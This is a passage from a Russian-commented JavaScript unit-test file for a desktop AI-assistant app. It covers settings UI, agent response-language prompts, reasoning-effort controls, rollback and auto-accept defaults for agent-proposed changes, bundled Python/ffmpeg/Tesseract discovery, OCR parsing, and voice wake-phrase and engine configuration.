    'id="btnSaveSettings"', 'class="effort-choice"', 'data-effort-choice="auto"', 'data-effort-choice="none"',
    'data-effort-choice="low"', 'data-effort-choice="high"', 'data-effort-choice="xhigh"',
  ]) assert.ok(html.includes(needle), 'нет в index.html: ' + needle);
  assert.ok(!html.includes('id="setEffort"'), 'старый select усилия заменён кликабельными карточками');
  assert.ok(html.indexOf('data-stab="general"') < html.indexOf('data-stab="model"'), '«Общие» — первая вкладка');
  const ids = {};
  for (const m of html.matchAll(/\sid="([^"]+)"/g)) ids[m[1]] = (ids[m[1]] || 0) + 1;
  assert.deepEqual(Object.entries(ids).filter(([, n]) => n > 1), [], 'нет дублирующихся id');
  // Стили: широкое окно и вертикальная боковая панель; в компактном доке — горизонтальная лента
  for (const needle of [
    'width: min(1180px, 100%);', 'max-width: 1180px;', '.settings-shell { display: flex;',
    'width: 236px;', '.settings-tab.active .stab-ic { color: var(--accent); }',
    '.theme-choice { display: grid;', '.theme-option.active {', '.accent-swatch {', '.accent-preview-btn {',
    'body.dock:not(.app-fullscreen) .settings-shell { flex-direction: column; }',
    'body.dock:not(.app-fullscreen) .settings-tabs {', '@media (max-width: 760px) {',
    '--accent-rgb: 0, 113, 227;', '--accent-soft: rgba(var(--accent-rgb), .1);', '--accent-light: #3395ff;',
  ]) assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  // Акцентные цвета используют переменные темы, а не жёсткий синий
  assert.ok((css.match(/rgba\(var\(--accent-rgb\)/g) || []).length > 50, 'акцентные rgba переведены на --accent-rgb');
  assert.ok(!css.includes('rgba(0, 113, 227,'), 'не осталось жёстких rgba(0, 113, 227, …)');
  assert.ok(!css.includes('#0077ed'), 'hover основных кнопок не привязан к жёсткому синему');
  // Логика: вкладка «Общие» по умолчанию, акценты, язык, тема, сохранение
  for (const needle of [
    "let settingsActiveTab = 'general';", 'const ACCENT_PRESETS = [', 'function applyAccentColor(',
    'function applyUiLanguage(', 'const UI_I18N = {', 'function renderAccentSwatches(', 'function syncAccentUi(',
    'function setAccentDraft(', 'function revertSettingsAccentPreview(', 'function setSettingsDraftTheme(',
    'function applyUiPreferencesFromStatus(', 'MutationObserver', 'localStorage.getItem(ACCENT_STORAGE_KEY)',
    'uiLang, agentLang, accentColor, theme: wantTheme', 'function syncSettingsPaneTitle()',
    'const EFFORT_LEVELS = [', 'function setEffortUi(', 'function getEffortUi(',
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  assert.ok(css.includes('.effort-choice { display: grid;') && css.includes('.effort-option.active {'));
  assert.ok(app.includes("const effort = getEffortUi();") && app.includes("document.querySelectorAll('#setEffortChoice [data-effort-choice]')"));
  assert.ok(app.includes('applyAccentColor(savedAccent, { persist: true })'));
  assert.ok(app.includes('applyAccentColor(settingsDraftAccent, { persist: false })'), 'предпросмотр не пишется в localStorage');
  assert.ok(app.includes("const savedTheme = j.theme === 'dark' ? 'dark' : 'light';"));
  // Язык применяется к размеченным элементам, в т.ч. кнопки/подсказки композера
  assert.ok(html.includes('data-i18n="tabGeneral"') && html.includes('data-i18n="newSession"') && html.includes('data-i18n-placeholder="searchSessions"'));
  assert.ok(app.includes("t(compactPlaceholder ? 'phBusyCompact' : 'phBusy')"));
  // Тёмная тема: refreshPluginUi выставляет data-theme по наличию плагина dark-theme
  assert.ok(app.includes("next.some((p) => p && p.id === 'dark-theme')"));
});

test('server: общие настройки — agentLang, accentColor и тема через /api/settings и /api/status', () => {
  const sv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  for (const needle of [
    "agentLang: 'auto',", "accentColor: '',", 'function normalizeAccentColor(v)',
    "s.agentLang = ['auto', 'ru', 'en'].includes(", 's.accentColor = normalizeAccentColor(src.accentColor);',
    "if ('agentLang' in body)", "if ('accentColor' in body)", "if ('theme' in body)",
    'themeResult = await applyUiTheme(th);',
    "pub.theme = dp && dp.enabled ? 'dark' : 'light';",
    "theme: themeResult ? themeResult.theme : (darkNow ? 'dark' : 'light'),",
    "uiLang: settings.uiLang === 'en' ? 'en' : 'ru', agentLang: settings.agentLang || 'auto',",
    'accentColor: normalizeAccentColor(settings.accentColor),',
    "theme: (() => { try { const p = pluginStore.get('dark-theme'); return p && p.enabled ? 'dark' : 'light'; } catch { return 'light'; } })(),",
  ]) assert.ok(sv.includes(needle), 'нет в server.js: ' + needle);
});

test('agent: язык ответов (agentLang / uiLang) добавляет инструкцию в системный промпт', () => {
  const dir = tmp('agent-lang');
  let settings = { workspace: dir, uiLang: 'ru', agentLang: 'en' };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings });
  const engine = { model: 'mock', contextLength: 100000, async chat() { return {}; } };
  const agent = new Agent({ engine, registry });
  const en = agent.buildSystemPrompt([], { workspace: dir }, []);
  assert.ok(en.includes('## Response language') && en.includes('Always reply in English'), 'agentLang=en → английская инструкция');
  assert.ok(!en.includes('## Язык ответов'), 'при agentLang=en нет русской инструкции');
  settings = { workspace: dir, uiLang: 'en', agentLang: 'auto' };
  assert.ok(agent.buildSystemPrompt([], { workspace: dir }, []).includes('Always reply in English'), 'auto → как язык интерфейса (en)');
  settings = { workspace: dir, uiLang: 'en', agentLang: 'ru' };
  const ru = agent.buildSystemPrompt([], { workspace: dir }, []);
  assert.ok(ru.includes('## Язык ответов') && ru.includes('Всегда отвечай на русском языке'), 'agentLang=ru → русская инструкция');
  assert.ok(!ru.includes('## Response language'), 'при agentLang=ru нет английской инструкции');
  settings = { workspace: dir, uiLang: 'ru', agentLang: 'auto' };
  assert.ok(agent.buildSystemPrompt([], { workspace: dir }, []).includes('Всегда отвечай на русском языке'), 'auto → как язык интерфейса (ru)');
  try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* */ }
});

test('ui: HTML-страницы открываются в браузере, можно переключить в редактор', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const browserTool = fs.readFileSync(path.join(ROOT, 'src', 'builtin', 'browser.js'), 'utf8');
  const agent = fs.readFileSync(path.join(ROOT, 'src', 'agent.js'), 'utf8');
  for (const needle of ['id="browserHtmlBar"', 'data-html-view="browser"', 'data-html-view="editor"', 'id="browserHtmlLabel"', 'HTML-файл']) {
    assert.ok(html.includes(needle), 'нет в index.html: ' + needle);
  }
  for (const needle of [
    'function isHtmlPreviewFile(', 'function applyHtmlFileTabView(', 'function switchHtmlFileTabView(', 'function syncHtmlViewBar(',
    "if (isHtmlPreviewFile(pathStr)) return 'frame';",
    "tab.kind = (htmlFile && target.mode === 'editor') ? 'code' : browserFileKind(tab.path);",
    "applyHtmlFileTabView(existing, target.mode === 'editor' ? 'editor' : 'browser')",
    "const mode = (isHtmlPreviewFile(tab.path) && tab.kind === 'code') ? 'editor' : '';",
    "saved.mode === 'editor' ? { mode: 'editor' } : {}",
    "switchHtmlFileTabView(tab, btn.dataset.htmlView)",
    "toast((browserFileKind(rel) === 'code' ? 'Открываю в редакторе кода: ' : 'Открываю во встроенном браузере: ') + title)",
    "toast('В браузере показан сохранённый файл — несохранённые правки остались в редакторе')",
    "addEventListener('click', (e) => {\n      const btn = e.target.closest('[data-html-view]');",
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  for (const needle of ['.browser-html-bar {', '.browser-html-bar.hidden {', '.bhb-switch {', '.bhb-btn.active {']) {
    assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  }
  // open_browser: HTML по умолчанию в браузере, mode:'editor' — сразу редактор
  for (const needle of ["mode: { type: 'string', enum: ['browser', 'editor']", "const isHtmlLike = ['html', 'htm', 'xhtml'].includes", "if (String(args.mode || '').toLowerCase() === 'editor' && isHtmlLike) target.mode = 'editor';", "target.mode === 'editor' ? ' в редакторе кода' : ' в панели браузера'"]) {
    assert.ok(browserTool.includes(needle), 'нет в браузерном инструменте: ' + needle);
  }
  assert.ok(agent.includes('HTML-страницы по умолчанию показываются в браузере') && agent.includes('mode="editor"'));
});

test('ui: «Усилие размышления» — кликабельные карточки, значение уходит в настройки', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  for (const v of ['auto', 'none', 'low', 'high', 'xhigh']) assert.ok(html.includes(`data-effort-choice="${v}"`), 'нет варианта усилия: ' + v);
  assert.ok(!html.includes('<select id="setEffort">') && html.includes('id="setEffortChoice"'));
  assert.ok(app.includes("const EFFORT_LEVELS = ['auto', 'none', 'low', 'high', 'xhigh'];"));
  assert.ok(app.includes("effortChoice.addEventListener('click', (e) => {") && app.includes("setEffortUi(btn.dataset.effortChoice);"));
  assert.ok(app.includes("effortChoice.addEventListener('keydown', (e) => {"));
  assert.ok(app.includes('setEffortUi([\'auto\', \'none\', \'low\', \'high\', \'xhigh\'].includes(set.effort)'));
  assert.ok(app.includes('const effort = getEffortUi();') && app.includes('effort, maxSteps, autoReflect'));
  for (const needle of ['.effort-choice { display: grid;', '.effort-option {', '.effort-option.active {', '.effort-option.active b { color: var(--accent); }']) {
    assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  }
  // Остальные select получили явную стрелку (в Electron нативный вид пропадал)
  assert.ok(css.includes('.field select {') && css.includes("appearance: none; -webkit-appearance: none; cursor: pointer; padding-right: 34px;"));
});

test('evolution: применение с проверкой, откат конкретного предложения и авто-принятие (по умолчанию выкл.)', async () => {
  const { ProposalStore } = require('../src/proposals');
  const dir = tmp('evolve');
  const skillStore = new SkillStore(dir);
  await skillStore.init();
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => ({}) });
  await registry.init();
  const proposals = new ProposalStore(dir, { registry, skillStore });
  await proposals.init();

  // Инструмент: применить → загружен → откатить → файл и регистрация удалены
  const recTool = await proposals.create({
    type: 'tool', title: 'Echo tool',
    content: "module.exports = { name: 'e2e_echo', description: 'echo', parameters: { type: 'object', properties: {} }, async execute(a) { return String((a && a.text) || 'ok'); } };",
  });
  const applied = await proposals.apply(recTool.id, { safeCheck: true });
  assert.equal(applied.status, 'applied');
  assert.ok(fs.existsSync(path.join(dir, 'tools', 'e2e_echo.js')));
  assert.ok(registry.tools.has('e2e_echo'));
  assert.ok(Array.isArray(applied.applied.files) && applied.applied.files[0].existed === false, 'снимок файлов сохранён');
  const rolled = await proposals.rollback(recTool.id);
  assert.equal(rolled.status, 'rolled_back');
  assert.ok(!fs.existsSync(path.join(dir, 'tools', 'e2e_echo.js')));
  assert.ok(!registry.tools.has('e2e_echo'));
  await assert.rejects(() => proposals.rollback(recTool.id), /уже откачено/);

  // Навык: перезапись существующего навыка откатывает прежнее содержимое
  await skillStore.write({ name: 'keep_skill', description: 'old', body: 'old body' });
  const oldContent = fs.readFileSync(path.join(dir, 'skills', 'keep_skill.md'), 'utf8');
  const recSkill = await proposals.create({
    type: 'skill', title: 'New skill',
    content: '---\nname: keep_skill\ndescription: new\nkeywords: a\n---\n\nnew body',
  });
  await proposals.apply(recSkill.id, { safeCheck: true });
  assert.notEqual(fs.readFileSync(path.join(dir, 'skills', 'keep_skill.md'), 'utf8'), oldContent);
  await proposals.rollback(recSkill.id);
  assert.equal(fs.readFileSync(path.join(dir, 'skills', 'keep_skill.md'), 'utf8'), oldContent);
  assert.ok(skillStore.skills.has('keep_skill'));

  // Безопасный режим проверки: ошибка проверки → автооткат, предложение остаётся pending с ошибкой
  const bad = await proposals.create({
    type: 'tool', title: 'Broken verify',
    content: "module.exports = { name: 'verify_fail', description: 'x', async execute() { return 'x'; } };",
  });
  proposals.verify = async () => { throw new Error('health check failed'); };
  await assert.rejects(() => proposals.apply(bad.id, { safeCheck: true }), /health check failed/);
  assert.ok(!fs.existsSync(path.join(dir, 'tools', 'verify_fail.js')), 'файл неудачного предложения удалён');
  assert.ok(!registry.tools.has('verify_fail'), 'инструмент не остался в реестре');
  const badReloaded = (await proposals.list()).find((p) => p.id === bad.id);
  assert.equal(badReloaded.status, 'pending');
  assert.match(badReloaded.lastError, /health check failed/);
  proposals.verify = null;

  // Авто-принятие через propose_change: по умолчанию выключено, при autoAccept=true применяется сразу
  const evo = require('../src/builtin/evolution');
  const proposeTool = evo.find((t) => t.name === 'propose_change');
  const offRes = await proposeTool.execute(
    { type: 'prompt_extension', title: 'ext off', content: 'Always test.' },
    { proposals, settings: { evolution: { autoAccept: false, safeCheck: true } } },
  );
  assert.match(offRes, /ждёт решения/);
  const pOff = (await proposals.list()).find((p) => p.title === 'ext off');
  assert.equal(pOff.status, 'pending');
  const onRes = await proposeTool.execute(
    { type: 'prompt_extension', title: 'ext on', content: 'Always verify.' },
    { proposals, settings: { evolution: { autoAccept: true, safeCheck: true } } },
  );
  assert.match(onRes, /автоматически применено/);
  const pOn = (await proposals.list()).find((p) => p.title === 'ext on');
  assert.equal(pOn.status, 'applied');
  assert.equal(pOn.autoAccepted, true);
  const extFile = path.join(dir, 'data', 'extensions', pOn.id + '.md');
  assert.ok(fs.existsSync(extFile));
  await proposals.rollback(pOn.id);
  assert.ok(!fs.existsSync(extFile), 'откат prompt_extension удаляет файл расширения');
  try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* */ }
});

test('evolution: UI и API — кнопка «Откатить», безопасный режим проверки, авто-принятие выкл. по умолчанию', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const sv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const proposals = fs.readFileSync(path.join(ROOT, 'src', 'proposals.js'), 'utf8');
  assert.ok(html.includes('id="evoAutoAccept">') && !/id="evoAutoAccept"[^>]*checked/.test(html), 'авто-принятие по умолчанию выключено');
  assert.ok(html.includes('id="evoSafeCheck" checked'), 'безопасный режим проверки включён по умолчанию');
  assert.ok(html.includes('FERST_SAFE_MODE=1') && html.includes('--safe-mode'));
  for (const needle of [
    'async function saveEvolutionSettingsUi()', "data-act=\"rollback\"", 'Откатить', 'Откатить предложение?',
    "p.status === 'rolled_back' ? 'откачено'", "p.status === 'applied' ? (p.autoAccepted ? 'применено автоматически' : 'применено')",
    'if (act === \'rollback\')', 'Предложение откатано', 'p.lastError',
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  assert.ok(css.includes('.proposal-card.rolled_back {') && css.includes('.proposal-error {') && css.includes('.evo-settings {'));
  assert.ok(sv.includes('evolution: { autoAccept: false, safeCheck: true },'));
  assert.ok(sv.includes('function normalizeEvolutionConfig(raw)') && sv.includes('s.evolution = normalizeEvolutionConfig(src.evolution);'));
  assert.ok(sv.includes("pathname.match(/^\\/api\\/proposals\\/([\\w-]+)\\/(apply|reject|rollback)$/)"));
  assert.ok(sv.includes('proposals.rollback(id)') && sv.includes('safeCheck: normalizeEvolutionConfig(settings.evolution).safeCheck'));
  assert.ok(sv.includes('safeMode: process.env.FERST_SAFE_MODE === \'1\'')); 
  assert.ok(/if \(process\.argv\.includes\('--safe-mode'\)\) process\.env\.FERST_SAFE_MODE = '1';/.test(sv));
  for (const needle of ['async rollback(id)', 'async _verifyApplied(', 'rec.applied = { ...snapshot', 'Проверка не пройдена — изменения откатаны', 'if (process.env.FERST_SAFE_MODE === \'1\')']) {
    assert.ok(proposals.includes(needle), 'нет в proposals.js: ' + needle);
  }
  assert.ok(require('../src/builtin/evolution').find((t) => t.name === 'propose_change').execute.toString().includes('autoAccept'));
});

test('composer: меню у «Отправить» — режим plan/build и уровень мышления модели', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const sv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const agent = fs.readFileSync(path.join(ROOT, 'src', 'agent.js'), 'utf8');
  for (const needle of ['id="btnComposerMenu"', 'id="composerModeMenu"', 'data-mode-choice="build"', 'data-mode-choice="plan"', 'id="composerEffortChoices"', 'data-effort-choice="auto"', 'data-effort-choice="xhigh"', 'id="composerModeText"']) {
    assert.ok(html.includes(needle), 'нет в index.html: ' + needle);
  }
  assert.ok(html.indexOf('id="btnComposerMenu"') < html.indexOf('id="btnSend"'), 'кнопка меню рядом с «Отправить»');
  for (const needle of ['.mode-btn {', '.mode-btn.plan-active {', '.composer-mode-menu {', '.cmm-mode.active {', '.cmm-effort.active {', 'body.dock:not(.app-fullscreen) .mode-btn-text { display: none; }']) {
    assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  }
  for (const needle of [
    'function syncComposerModeUi()', 'function toggleComposerModeMenu()', 'function setComposerMode(mode)', 'async function setComposerEffort(effort)',
    "if (!('mode' in extraBody) && state.composerMode === 'plan') extraBody.mode = 'plan';",
    "if (!('effort' in extraBody)) extraBody.effort = state.composerEffort || 'high';",
    "localStorage.setItem('ferst.composerMode.v1', state.composerMode)", "extraBody: { mode: 'build' }",
    "$('#btnComposerMenu').addEventListener('click'", "const modeBtn = e.target.closest('[data-mode-choice]');", "const effBtn = e.target.closest('[data-effort-choice]');",
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  // Сервер: mode:'plan' уже даёт только чтение (PLAN_MODE_TOOLS), effort передаётся в агент и движок
  assert.ok(sv.includes("const planMode = body.mode === 'plan';") && sv.includes('baseAllowedTools = PLAN_MODE_TOOLS;'));
  assert.ok(sv.includes('const reqEffortRaw = String(body.effort || body.reasoningEffort || \'\').toLowerCase();') && sv.includes('reasoningEffort: reqEffort,'));
  assert.ok(agent.includes('allowedTools = null, takeSteer = null, reasoningEffort = undefined,'));
  assert.ok(agent.includes('...(reasoningEffort !== undefined ? { reasoningEffort } : {}),'));
});

test('runtime-tools: встроенные Python, ffmpeg и Tesseract ищутся в runtime, добавляются в PATH и TESSDATA_PREFIX', () => {
  const rt = require('../src/runtime-tools');
  const dir = tmp('runtime-tools');
  const isWin = process.platform === 'win32';
  const pyRel = isWin ? 'python/python.exe' : 'python/bin/python3';
  const ffRel = isWin ? 'ffmpeg/bin/ffmpeg.exe' : 'ffmpeg/bin/ffmpeg';
  const tessRel = isWin ? 'tesseract/tesseract.exe' : 'tesseract/bin/tesseract';
  const tessdataRel = isWin ? 'tesseract/tessdata' : 'tesseract/share/tessdata';
  const put = (rel, text = 'x') => { const p = path.join(dir, ...rel.split('/')); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, text, 'utf8'); return p; };
  const pyPath = put(pyRel); const ffPath = put(ffRel); const tessPath = put(tessRel);
  const tessDir = path.join(dir, ...tessdataRel.split('/'));
  fs.mkdirSync(tessDir, { recursive: true });
  fs.writeFileSync(path.join(tessDir, 'rus.traineddata'), 'd', 'utf8');
  fs.writeFileSync(path.join(tessDir, 'eng.traineddata'), 'd', 'utf8');
  const saved = {};
  for (const k of ['FERST_TOOLS_DIR', 'TESSDATA_PREFIX', 'FERST_PYTHON', 'FFMPEG_PATH', 'FERST_TESSERACT', 'TESSERACT_PATH', 'PYTHON_EXECUTABLE']) saved[k] = process.env[k];
  try {
    process.env.FERST_TOOLS_DIR = dir;
    delete process.env.TESSDATA_PREFIX; delete process.env.FERST_PYTHON; delete process.env.FFMPEG_PATH; delete process.env.FERST_TESSERACT; delete process.env.TESSERACT_PATH; delete process.env.PYTHON_EXECUTABLE;
    assert.equal(rt.pythonBundled(), pyPath);
    assert.equal(rt.ffmpegBundled(), ffPath);
    assert.equal(rt.tesseractBundled(), tessPath);
    assert.equal(rt.tessdataBundled(), tessDir);
    assert.equal(rt.pythonCommands()[0], pyPath);
    assert.ok(rt.pythonCommands().includes(isWin ? 'python' : 'python3'), 'системный python3 включён в кандидаты');
    assert.ok(rt.ffmpegCommands().includes(ffPath) && rt.tesseractCommands().includes(tessPath));
    const aug = rt.augmentEnv({ PATH: 'C:\\Windows' });
    assert.ok(aug.PATH.startsWith(path.dirname(pyPath)), 'PATH начинается со встроенного python');
    assert.ok(aug.PATH.split(path.delimiter).includes(path.dirname(ffPath)));
    assert.ok(aug.PATH.split(path.delimiter).includes(path.dirname(tessPath)));
    assert.equal(aug.TESSDATA_PREFIX, tessDir);
    assert.equal(aug.FERST_PYTHON, pyPath);
    assert.equal(aug.FFMPEG_PATH, ffPath);
    assert.equal(aug.FERST_TESSERACT, tessPath);
    const info = rt.info();
    assert.equal(info.python, pyPath);
  } finally {
    for (const k of Object.keys(saved)) { if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k]; }
    try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* */ }
  }
  // Интеграция: Python-детект, ffmpeg, библиотека/ZIM-декомпрессия, OCR (Tesseract) и инструмент ocr_image
  const toolsSrc = fs.readFileSync(path.join(ROOT, 'src', 'tools.js'), 'utf8');
  const mediaSrc = fs.readFileSync(path.join(ROOT, 'src', 'builtin', 'media.js'), 'utf8');
  const pcSrc = fs.readFileSync(path.join(ROOT, 'src', 'builtin', 'pc.js'), 'utf8');
  const libSrc = fs.readFileSync(path.join(ROOT, 'src', 'library.js'), 'utf8');
  const zimSrc = fs.readFileSync(path.join(ROOT, 'src', 'zim-reader.js'), 'utf8');
  const ocrTool = fs.readFileSync(path.join(ROOT, 'tools', 'ocr_image.js'), 'utf8');
  assert.ok(toolsSrc.includes('runtimeTools.pythonCommands()') && toolsSrc.includes('async loadCustom()') && toolsSrc.includes("process.env.FERST_SAFE_MODE === '1'"));
  assert.ok(mediaSrc.includes('runtimeTools.ffmpegBundled()'));
  assert.ok(pcSrc.includes("const ocrMod = require('../ocr')") && pcSrc.includes('ocrMod.runOcr(abs'));
  assert.ok(libSrc.includes("require('./runtime-tools').pythonCommands()") && zimSrc.includes("require('./runtime-tools').pythonCommands()"));
  assert.ok(ocrTool.includes("require(path.join(__dirname, '..', 'src', 'ocr'))") && ocrTool.includes('WinRT-скрипт'));
  assert.ok(fs.existsSync(path.join(ROOT, 'src', 'ocr.js')) && fs.existsSync(path.join(ROOT, 'src', 'runtime-tools.js')));
});

test('ocr: разбор TSV Tesseract с координатами строк и смещением области', () => {
  const { parseTsv } = require('../src/ocr');
  const tsv = [
    'level\tpage_num\tblock_num\tpar_num\tline_num\tword_num\tleft\ttop\twidth\theight\tconf\ttext',
    '5\t1\t1\t1\t1\t1\t10\t20\t30\t12\t95\tHello',
    '5\t1\t1\t1\t1\t2\t45\t20\t25\t12\t90\tworld',
    '5\t1\t1\t1\t2\t1\t10\t50\t40\t12\t88\tSecond',
    '4\t1\t1\t1\t1\t0\t10\t20\t60\t12\t-1\t',
  ].join('\n');
  const lines = parseTsv(tsv, 100, 200);
  assert.equal(lines.length, 2);
  assert.equal(lines[0].text, 'Hello world');
  assert.equal(lines[0].cx, Math.round((10 + 70) / 2 + 100));
  assert.equal(lines[0].cy, Math.round(26 + 200));
  assert.equal(lines[1].text, 'Second');
  assert.equal(lines[1].cx, 130);
});

test('voice-core: фразы активации, стоп-слова, разбиение текста для TTS и язык', () => {
  assert.equal(VoiceCore.normalizeSpeechText('  Фёрст, ПРИВЕТ!!! '), 'ферст привет');
  const wake = VoiceCore.matchWakePhrase('Ферст, привет! Как дела?', 'Ферст привет');
  assert.ok(wake);
  assert.equal(wake.remainder, 'Как дела?');
  assert.equal(VoiceCore.matchWakePhrase('Эй, Ферст привет', ['Ферст привет']).remainder, '');
  assert.equal(VoiceCore.matchWakePhrase('Привет ферст', ['Ферст привет']), null);
  assert.equal(VoiceCore.matchWakePhrase('Это было давно. Ферст привет', ['Ферст привет']), null);
  assert.ok(VoiceCore.matchStopPhrase('Стоп!', ['стоп', 'хватит']));
  assert.ok(VoiceCore.matchStopPhrase('пожалуйста, хватит', ['стоп', 'хватит']));
  assert.ok(VoiceCore.matchStopPhrase('Ферст, замолчи', ['стоп', 'замолчи']));
  assert.equal(VoiceCore.matchStopPhrase('расскажи про стоп-кран', ['стоп', 'хватит']), null);
  assert.equal(VoiceCore.matchStopPhrase('стоп-кран', ['стоп']), null);
  const parts = VoiceCore.splitTextForSpeech('Длинное предложение для проверки разбиения текста на куски. '.repeat(12), 120);
  assert.ok(parts.length > 2);
  assert.ok(parts.every((x) => x.length <= 120 && x.length > 0));
  assert.equal(VoiceCore.browserLang('ru'), 'ru-RU');
  assert.equal(VoiceCore.browserLang('en-US'), 'en-US');
  assert.equal(VoiceCore.languageCode('ru-RU'), 'ru');
  assert.equal(VoiceCore.languageCode('auto'), 'auto');
  assert.deepEqual(VoiceCore.parsePhraseList(' Ферст привет,\nпривет ферст; Ферст привет '), ['Ферст привет', 'привет ферст']);
  assert.ok(VoiceCore.stripMarkdownForSpeech('# Заголовок\n**жирный** [ссылка](https://x) и `код`').includes('ссылка'));
  assert.ok(!VoiceCore.stripMarkdownForSpeech('```js\nlet a = 1;\n```\nГотово').includes('let a'));
});

test('voice: настройки движков, секреты API, слияние и каталог Whisper/Silero', () => {
  const def = voiceLib.normalizeVoiceConfig(undefined);
  assert.ok(def.engines.some((e) => e.kind === 'stt' && e.type === 'whispercpp' && e.id === 'whisper-local'));
  assert.ok(def.engines.some((e) => e.kind === 'stt' && e.type === 'faster-whisper'));
  assert.ok(def.engines.some((e) => e.kind === 'tts' && e.type === 'silero' && e.id === 'silero-local'));
  assert.ok(def.engines.some((e) => e.id === 'api-stt' && e.type === 'openai'));
  assert.equal(def.input.engineId, 'browser-stt');
  assert.equal(def.output.engineId, 'browser-tts');
  assert.equal(def.wake.enabled, false);
  assert.ok(def.wake.phrases.includes('Ферст привет'));
  assert.ok(def.wake.stopPhrases.includes('стоп'));
  assert.equal(def.wake.followUpSec, 15);
  // Сохранение голоса с ключом API, фразами и настройками «умной колонки»
  const saved = voiceLib.mergeVoiceConfig({
    input: { engineId: 'api-stt' },
    wake: { enabled: true, phrases: 'Ферст привет, Привет, Ферст', greeting: 'Привет!', followUpSec: 7, stopPhrases: 'стоп, хватит' },
    engines: [
      { id: 'browser-stt', kind: 'stt', type: 'browser', name: 'Браузер' },
      { id: 'browser-tts', kind: 'tts', type: 'browser', name: 'Браузер' },
      { id: 'api-stt', kind: 'stt', type: 'openai', name: 'Мой Whisper API', baseUrl: 'http://127.0.0.1:8000/v1', apiKey: 'sk-voice-secret-1234', model: 'whisper-1' },
    ],
  }, def);
  assert.equal(saved.wake.enabled, true);
  assert.deepEqual(saved.wake.phrases, ['Ферст привет', 'Привет', 'Ферст']);
  assert.deepEqual(saved.wake.stopPhrases, ['стоп', 'хватит']);
  assert.equal(saved.wake.followUpSec, 7);
  assert.equal(saved.input.engineId, 'api-stt');
  assert.equal(saved.output.engineId, 'browser-tts');
  assert.equal(saved.engines.find((e) => e.id === 'api-stt').apiKey, 'sk-voice-secret-1234');
  const pub = voiceLib.publicVoiceConfig(saved);
  const pubEng = pub.engines.find((e) => e.id === 'api-stt');
  assert.equal(pubEng.apiKey, '');
  assert.equal(pubEng.hasApiKey, true);
  assert.ok(pubEng.apiKeyHint.endsWith('1234'));
  assert.ok(!JSON.stringify(pub).includes('sk-voice-secret'));
  // Пустой apiKey сохраняет прежний ключ; clearApiKey — очищает
  const kept = voiceLib.mergeVoiceConfig({
    engines: [
      { id: 'browser-stt', kind: 'stt', type: 'browser', name: 'Браузер' },
      { id: 'browser-tts', kind: 'tts', type: 'browser', name: 'Браузер' },
      { id: 'api-stt', kind: 'stt', type: 'openai', name: 'Переименован', baseUrl: 'http://127.0.0.1:8000/v1', apiKey: '', model: 'whisper-1' },
    ],
  }, saved);
  assert.equal(kept.engines.find((e) => e.id === 'api-stt').apiKey, 'sk-voice-secret-1234');
  assert.equal(kept.engines.find((e) => e.id === 'api-stt').name, 'Переименован');
  const cleared = voiceLib.mergeVoiceConfig({
    engines: [
      { id: 'browser-stt', kind: 'stt', type: 'browser', name: 'Браузер' },
      { id: 'browser-tts', kind: 'tts', type: 'browser', name: 'Браузер' },
      { id: 'api-stt', kind: 'stt', type: 'openai', name: 'API', baseUrl: 'http://127.0.0.1:8000/v1', apiKey: '', clearApiKey: true },
    ],
  }, kept);
  assert.equal(cleared.engines.find((e) => e.id === 'api-stt').apiKey, '');
  // Частичное обновление не затирает движки и остальные поля
  const partial = voiceLib.mergeVoiceConfig({ wake: { followUpSec: 999, bargeIn: false } }, saved);
  assert.equal(partial.wake.followUpSec, 300);
  assert.equal(partial.wake.bargeIn, false);
  assert.equal(partial.wake.enabled, true);
  assert.equal(partial.input.engineId, 'api-stt');
  assert.ok(partial.engines.some((e) => e.id === 'api-stt' && e.apiKey));
  // Каталог шаблонов и наличие локальных helper-скриптов
  const cat = voiceLib.voiceCatalog();
  assert.ok(cat.presets.stt.some((p) => p.key === 'whispercpp') && cat.presets.stt.some((p) => p.key === 'faster-whisper'));
  assert.ok(cat.presets.stt.some((p) => p.key === 'openai') && cat.presets.tts.some((p) => p.key === 'silero'));
  assert.equal(cat.diagnostics.fasterWhisperScript, true);
  assert.equal(cat.diagnostics.sileroScript, true);
  assert.ok(fs.existsSync(path.join(ROOT, 'tools', 'voice', 'faster_whisper_stt.py')));
  assert.ok(fs.existsSync(path.join(ROOT, 'tools', 'voice', 'silero_tts.py')));
  // Установка в один клик: модели Whisper на выбор, Silero всегда последняя версия
  assert.ok(Array.isArray(cat.install.whisper.models) && cat.install.whisper.models.some((m) => m.id === 'small') && cat.install.whisper.models.some((m) => m.id === 'large-v3-turbo'));
  assert.equal(cat.install.whisper.defaultModel, 'small');
  assert.equal(cat.install.silero.latest, true);
